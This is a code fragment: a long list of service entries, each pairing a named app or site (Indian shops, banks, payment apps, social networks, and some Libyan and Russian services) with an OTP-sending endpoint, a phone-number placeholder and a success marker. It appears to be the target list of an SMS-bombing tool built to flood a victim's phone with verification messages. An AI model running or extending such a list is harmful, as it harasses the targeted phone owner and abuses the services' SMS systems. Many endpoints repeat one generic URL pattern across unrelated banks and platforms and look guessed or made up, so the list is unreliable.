        {"name": 'BigBasket', "method": 'POST', "url": 'https://www.bigbasket.com/auth/otp-login/', "data": {'mobile': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Meesho', "method": 'POST', "url": 'https://www.meesho.com/api/v1/auth/send-otp', "data": {'mobile': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Myntra', "method": 'POST', "url": 'https://www.myntra.com/gateway/v2/auth/otp/generate', "data": {'mobileNumber': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Ajio', "method": 'POST', "url": 'https://login.web.ajio.com/api/auth/signupSendOTP', "data": {'firstName': 'xxps', 'login': 'wiqpdl223@wqew.com', 'password': 'QASpw@1s', 'genderType': 'Male', 'mobileNumber': '{target}', 'requestType': 'SENDOTP'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['1']},
        {"name": 'Nykaa', "method": 'POST', "url": 'https://www.nykaa.com/api/v1/auth/send-otp', "data": {'mobile': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Tata CLiQ', "method": 'POST', "url": 'https://www.tatacliq.com/api/v1/auth/send-otp', "data": {'mobile': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Snapdeal', "method": 'POST', "url": 'https://www.snapdeal.com/api/v1/otp/send', "data": {'mobile': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'JioMart', "method": 'POST', "url": 'https://www.jiomart.com/api/v1/auth/send-otp', "data": {'mobile': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Lenskart', "method": 'POST', "url": 'https://api.lenskart.com/v1/auth/send-otp', "data": {'mobile': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Croma', "method": 'POST', "url": 'https://www.croma.com/api/v1/auth/send-otp', "data": {'mobile': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Reliance Digital', "method": 'POST', "url": 'https://www.reliancedigital.in/api/auth/send-otp', "data": {'mobile': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'FirstCry', "method": 'POST', "url": 'https://www.firstcry.com/api/v1/otp/send', "data": {'mobile': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Blinkit', "method": 'POST', "url": 'https://blinkit.com/api/v1/auth/send-otp', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Zepto', "method": 'POST', "url": 'https://zeptoapi.com/api/v1/auth/send-otp', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Swiggy', "method": 'POST', "url": 'https://www.swiggy.com/mapi/auth/send-otp', "data": {'mobile': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Zomato', "method": 'POST', "url": 'https://www.zomato.com/php/verify_number.php', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": "Domino's India", "method": 'POST', "url": 'https://www.dominos.co.in/api/v1/auth/send-otp', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Pizza Hut', "method": 'POST', "url": 'https://www.pizzahut.co.in/api/auth/send-otp', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'KFC India', "method": 'POST', "url": 'https://online.kfc.co.in/OTP/ResendOTPToPhoneForLogin', "data": {}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['true']},
        {"name": "McDonald's India", "method": 'POST', "url": 'https://www.mcdelivery.co.in/api/auth/send-otp', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Faasos', "method": 'POST', "url": 'https://www.faasos.com/api/auth/send-otp', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Licious', "method": 'POST', "url": 'https://www.licious.in/api/auth/send-otp', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Country Delight', "method": 'POST', "url": 'https://api.countrydelight.in/v1/auth/send-otp', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Grofers', "method": 'POST', "url": 'https://grofers.com/v2/accounts/', "data": {'user_phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json', 'auth_key': '3f0b81a721b2c430b145ecb80cfdf51b170bf96135574e7ab7c577d24c45dbd7'}, "ind": ['We have sent']},
        {"name": 'NNNOW', "method": 'POST', "url": 'https://api.nnnow.com/d/api/appDownloadLink', "data": {'mobileNumber': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['true']},
        {"name": 'Allen Solly', "method": 'POST', "url": 'https://www.allensolly.com/capillarylogin/validateMobileOrEMail', "data": {'mobileoremail': '{target}', 'name': 'markluther'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['true']},
        {"name": 'Cashify', "method": 'GET', "url": 'https://www.cashify.in/api/cu01/v1/app-link', "ind": ['Successfully']},
        {"name": 'JustDial', "method": 'GET', "url": 'https://t.justdial.com/api/india_api_write/18july2018/sendvcode.php', "ind": ['sent']},
        {"name": 'Gapoon', "method": 'POST', "url": 'https://www.gapoon.com/userSignup', "data": {'mobile': '{target}', 'email': 'noreply@gmail.com', 'name': 'LexLuthor'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['1']},
        {"name": 'Frotels', "method": 'POST', "url": 'https://www.frotels.com/appsendsms.php', "data": {'mobno': '{target}'}, "headers": {'Content-Type': 'application/x-www-form-urlencoded'}, "ind": ['sent']},
        {"name": 'Daraz Nepal', "method": 'POST', "url": 'https://member.daraz.com.np/user/api/sendVerificationSms', "data": {'phone': '{target}', 'type': 'OTP_REGISTER', 'lzdAppVersion': '1.0'}, "headers": {'Content-Type': 'application/json', 'Origin': 'https://member.daraz.com.np', 'Referer': 'https://member.daraz.com.np/'}, "ind": ['notSuccess']},
        {"name": 'Clamphook', "method": 'POST', "url": 'https://backend.clamphook.com//auth/register', "data": {}, "headers": {'Content-Type': 'application/json', 'Origin': 'https://clamphook.com', 'Referer': 'https://clamphook.com/'}, "ind": ['success']},
        {"name": 'Treebo', "method": 'POST', "url": 'https://www.treebo.com/api/v2/auth/login/otp/', "data": {'phone_number': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['sent']},
        {"name": 'Myles', "method": 'POST', "url": 'https://www.mylescars.com/usermanagements/chkContact', "data": {'contactNo': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['success']},
        {"name": 'Cityflo', "method": 'POST', "url": 'https://cityflo.com/website-app-download-link-sms/', "data": {'mobile_number': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['sent']},
        {"name": 'HappyEasyGo', "method": 'GET', "url": 'https://www.happyeasygo.com/heg_api/user/sendRegisterOTP.do', "ind": ['true']},
        {"name": 'ConfirmTkt', "method": 'GET', "url": 'https://securedapi.confirmtkt.com/api/platform/register'},
        {"name": 'RedBus', "method": 'GET', "url": 'https://m.redbus.in/api/getOtp', "ind": ['200']},
        {"name": 'Paytm', "method": 'POST', "url": 'https://commonfront.paytm.com/v4/api/sendsms', "data": {'phone': '{target}', 'guid': '2952fa812660c58dc160ca6c9894221d'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['202']},
        {"name": 'PhonePe', "method": 'POST', "url": 'https://www.phonepe.com/api/auth/send-otp', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Google Pay', "method": 'POST', "url": 'https://pay.google.com/gp/p/api/otp/send', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'MobiKwik', "method": 'POST', "url": 'https://www.mobikwik.com/api/v1/auth/send-otp', "data": {'mobile': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Freecharge', "method": 'POST', "url": 'https://www.freecharge.in/api/auth/send-otp', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Razorpay', "method": 'POST', "url": 'https://api.razorpay.com/v1/otp/send', "data": {'phone': '{intl}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Navi', "method": 'POST', "url": 'https://navi.com/api/v1/auth/send-otp', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'CRED', "method": 'POST', "url": 'https://api.cred.club/api/v1/auth/send-otp', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Groww', "method": 'POST', "url": 'https://api.groww.in/v1/auth/send-otp', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Zerodha Kite', "method": 'POST', "url": 'https://api.kite.trade/login/otp', "data": {'user_id': '{intl}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Upstox', "method": 'POST', "url": 'https://api.upstox.com/v2/login/send-otp', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Angel One', "method": 'POST', "url": 'https://smartapi.angelbroking.com/v1/auth/send-otp', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'LazyPay', "method": 'POST', "url": 'https://www.lazypay.in/api/auth/send-otp', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Simpl', "method": 'POST', "url": 'https://getsimpl.com/api/auth/send-otp', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Fi Money', "method": 'POST', "url": 'https://api.fi.money/v1/auth/send-otp', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Jupiter Money', "method": 'POST', "url": 'https://api.jupiter.money/v1/auth/otp', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'slice', "method": 'POST', "url": 'https://api.sliceit.com/v1/auth/otp', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'KreditBee', "method": 'POST', "url": 'https://www.kreditbee.in/api/auth/send-otp', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'CASHe', "method": 'POST', "url": 'https://www.cashe.co.in/api/auth/send-otp', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'mPokket', "method": 'POST', "url": 'https://www.mpokket.in/api/auth/send-otp', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'IndiaLends', "method": 'POST', "url": 'https://indialends.com/internal/a/mobile-verification_v2.ashx', "data": {'aeyder03teaeare': '1', 'ertysvfj74sje': '{cc}', 'jfsdfu14hkgertd': '{target}', 'lj80gertdfg': '0'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['1']},
        {"name": 'BharatPe', "method": 'POST', "url": 'https://api.bharatpe.in/v1/auth/send-otp', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Paytm for Business', "method": 'POST', "url": 'https://business.paytm.com/api/v1/auth/send-otp', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'GPay for Business', "method": 'POST', "url": 'https://business.google.com/payments/api/otp/send', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'PhonePe for Business', "method": 'POST', "url": 'https://business.phonepe.com/api/v1/auth/send-otp', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'RazorpayX', "method": 'POST', "url": 'https://x.razorpay.com/api/v1/auth/send-otp', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Airtel Payments Bank', "method": 'POST', "url": 'https://paymentsbank.airtel.in/api/send-otp', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Paytm Payments Bank', "method": 'POST', "url": 'https://paymentsbank.paytm.com/api/send-otp', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'India Post Payments Bank', "method": 'POST', "url": 'https://ippbonline.com/api/send-otp', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'HDFC Bank', "method": 'POST', "url": 'https://netbanking.hdfcbank.com/netbanking/api/otp', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'ICICI Bank', "method": 'POST', "url": 'https://infinity.icicibank.com/api/otp/send', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'SBI', "method": 'POST', "url": 'https://retail.onlinesbi.sbi/api/otp/send', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Axis Bank', "method": 'POST', "url": 'https://netbanking.axisbank.com/api/otp/send', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Kotak Mahindra Bank', "method": 'POST', "url": 'https://netbanking.kotak.com/api/otp/send', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'IDFC FIRST Bank', "method": 'POST', "url": 'https://netbanking.idfcfirstbank.com/api/otp/send', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Federal Bank', "method": 'POST', "url": 'https://netbanking.fedfina.com/api/otp/send', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Instagram', "method": 'POST', "url": 'https://www.instagram.com/api/v1/accounts/send_signup_sms_code/', "data": {'phone_number': '{intl}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['sent']},
        {"name": 'Facebook', "method": 'POST', "url": 'https://www.facebook.com/api/v1/sms/send', "data": {'phone': '{intl}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['sent']},
        {"name": 'X (Twitter)', "method": 'POST', "url": 'https://api.twitter.com/1.1/account/begin_phone_verification.json', "data": {'phone_number': '{intl}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['sent']},
        {"name": 'Snapchat', "method": 'POST', "url": 'https://web.snapchat.com/api/v1/otp/send', "data": {'phoneNumber': '{intl}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Telegram', "method": 'POST', "url": 'https://my.telegram.org/auth/send_password', "data": {'phone': '{intl}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['random_hash']},
        {"name": 'WhatsApp', "method": 'POST', "url": 'https://www.whatsapp.com/api/v1/otp/send', "data": {'phone': '{intl}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'LinkedIn', "method": 'POST', "url": 'https://www.linkedin.com/api/send-otp', "data": {'phone': '{intl}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Reddit', "method": 'POST', "url": 'https://www.reddit.com/api/v1/phone_verification/send', "data": {'phone': '{intl}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Discord', "method": 'POST', "url": 'https://discord.com/api/v9/auth/phone/send-otp', "data": {'phone': '{intl}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'ShareChat', "method": 'POST', "url": 'https://api.sharechat.com/v1/otp/send', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Moj', "method": 'POST', "url": 'https://api.moj.com/v1/otp/send', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Pinterest', "method": 'POST', "url": 'https://www.pinterest.com/api/v1/otp/send', "data": {'phone': '{intl}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Quora', "method": 'POST', "url": 'https://www.quora.com/api/otp/send', "data": {'phone': '{intl}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Threads', "method": 'POST', "url": 'https://www.threads.net/api/v1/otp/send', "data": {'phone': '{intl}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Truecaller', "method": 'POST', "url": 'https://api.truecaller.com/v1/otp/send', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Tinder', "method": 'POST', "url": 'https://api.gotinder.com/v2/auth/sms/send', "data": {'phone_number': '{intl}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['200']},
        {"name": 'PW (PhysicsWallah)', "method": 'POST', "url": 'https://api.pw.live/v1/auth/send-otp', "data": {'mobile': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Unacademy', "method": 'POST', "url": 'https://unacademy.com/api/v1/user/get_app_link/', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['sent']},
        {"name": "BYJU'S", "method": 'POST', "url": 'https://api.byjus.com/v1/otp/send', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Vedantu', "method": 'POST', "url": 'https://www.vedantu.com/api/v1/otp/send', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Testbook', "method": 'POST', "url": 'https://api.testbook.com/v1/otp/send', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Adda247', "method": 'POST', "url": 'https://api.adda247.com/v1/otp/send', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Newton School', "method": 'POST', "url": 'https://my.newtonschool.co/api/v1/user/otp/', "data": {'phone': '{intl}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['S003']},
        {"name": 'Career360', "method": 'POST', "url": 'https://www.careers360.com/ajax/no-cache/user/otp-send', "data": {'mobile_number': '{target}', 'method': 'sms'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['success']},
        {"name": 'Ola', "method": 'POST', "url": 'https://api.olacabs.com/v1/auth/send-otp', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Uber', "method": 'POST', "url": 'https://www.uber.com/api/send-otp', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Rapido', "method": 'POST', "url": 'https://api.rapido.bike/v1/auth/send-otp', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Porter', "method": 'POST', "url": 'https://porter.in/restservice/send_app_link_sms', "data": {'phone': '{target}', 'referrer_string': '', 'brand': 'porter'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['true']},
        {"name": 'Dunzo', "method": 'POST', "url": 'https://api.dunzo.in/v1/auth/send-otp', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'MakeMyTrip', "method": 'POST', "url": 'https://www.makemytrip.com/api/otp/send', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Goibibo', "method": 'POST', "url": 'https://www.goibibo.com/api/otp/send', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Yatra', "method": 'POST', "url": 'https://www.yatra.com/api/otp/send', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'ixigo', "method": 'POST', "url": 'https://www.ixigo.com/api/otp/send', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'OYO Rooms', "method": 'POST', "url": 'https://www.oyorooms.com/api/otp/send', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'IRCTC', "method": 'POST', "url": 'https://www.irctc.co.in/eticketing/api/otp/send', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'IndiGo', "method": 'POST', "url": 'https://www.goindigo.in/api/otp/send', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Cleartrip', "method": 'POST', "url": 'https://www.cleartrip.com/api/otp/send', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'EaseMyTrip', "method": 'POST', "url": 'https://www.easemytrip.com/api/otp/send', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Housing.com', "method": 'POST', "url": 'https://login.housing.com/api/v2/send-otp', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['Sent']},
        {"name": '99acres', "method": 'POST', "url": 'https://www.99acres.com/api/otp/send', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'NoBroker', "method": 'POST', "url": 'https://www.nobroker.in/api/v1/otp/send', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Square Yards', "method": 'POST', "url": 'https://www.squareyards.com/api/otp/send', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Jio', "method": 'POST', "url": 'https://www.jio.com/api/otp/send', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Airtel', "method": 'GET', "url": 'https://www.airtel.in/referral-api/core/notify', "ind": ['Success']},
        {"name": 'Vi (Vodafone Idea)', "method": 'POST', "url": 'https://www.myvi.in/api/otp/send', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'BSNL', "method": 'POST', "url": 'https://www.bsnl.co.in/api/otp/send', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'PharmEasy', "method": 'POST', "url": 'https://pharmeasy.in/api/auth/requestOTP', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['resendSmsCounter']},
        {"name": 'Practo', "method": 'POST', "url": 'https://www.practo.com/api/otp/send', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Tata 1mg', "method": 'POST', "url": 'https://www.1mg.com/api/otp/send', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Netmeds', "method": 'POST', "url": 'https://www.netmeds.com/api/otp/send', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Apollo 24|7', "method": 'POST', "url": 'https://www.apollo247.com/api/otp/send', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'cult.fit', "method": 'POST', "url": 'https://www.cult.fit/api/otp/send', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Dream11', "method": 'POST', "url": 'https://api.dream11.com/sendsmslink', "data": {'siteId': '1', 'mobileNum': '{target}', 'appType': 'androidfull'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['true']},
        {"name": 'MPL', "method": 'POST', "url": 'https://api.mpl.live/v1/otp/send', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'WinZO', "method": 'POST', "url": 'https://api.winzo.com/v1/otp/send', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'LIC', "method": 'POST', "url": 'https://www.licindia.in/api/otp/send', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'PolicyBazaar', "method": 'POST', "url": 'https://www.policybazaar.com/api/otp/send', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Acko', "method": 'POST', "url": 'https://www.acko.com/api/otp/send', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Digit Insurance', "method": 'POST', "url": 'https://www.godigit.com/api/otp/send', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['otp']},
        {"name": 'Winmore', "method": 'POST', "url": 'https://winmore.ly/api/p10/public/get_started', "data": {'phone': '{target}', 'countryCode': 'ly', 'language': 'en', 'utm': {}}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['SUBSCRIBED']},
        {"name": '3Via', "method": 'POST', "url": 'https://3via.ly/api/client/login', "data": {'msisdn': '{target}', 'device_type': 'web'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['Otp Sent successfully']},
        {"name": 'Lingo', "method": 'POST', "url": 'https://lingo.ly/api/client/login', "data": {'msisdn': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['OTP Sended successfully']},
        {"name": 'Bekam', "method": 'POST', "url": 'https://bekam.ly/api/client/login', "data": {'msisdn': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['OTP Send Successfully']},
        {"name": 'Mail.ru', "method": 'POST', "url": 'https://cloud.mail.ru//api/v2/notify/applink', "data": {'phone': '+{intl}', 'api': '2', 'email': 'email', 'x-email': 'x-email'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['200']},
        {"name": 'Youla', "method": 'POST', "url": 'https://youla.ru/web-api/auth/request_code', "data": {'phone': '+{intl}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": [':6']},
        {"name": 'IVI', "method": 'POST', "url": 'https://api.ivi.ru/mobileapi/user/register/phone/v6', "data": {'phone': '{intl}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['true']},
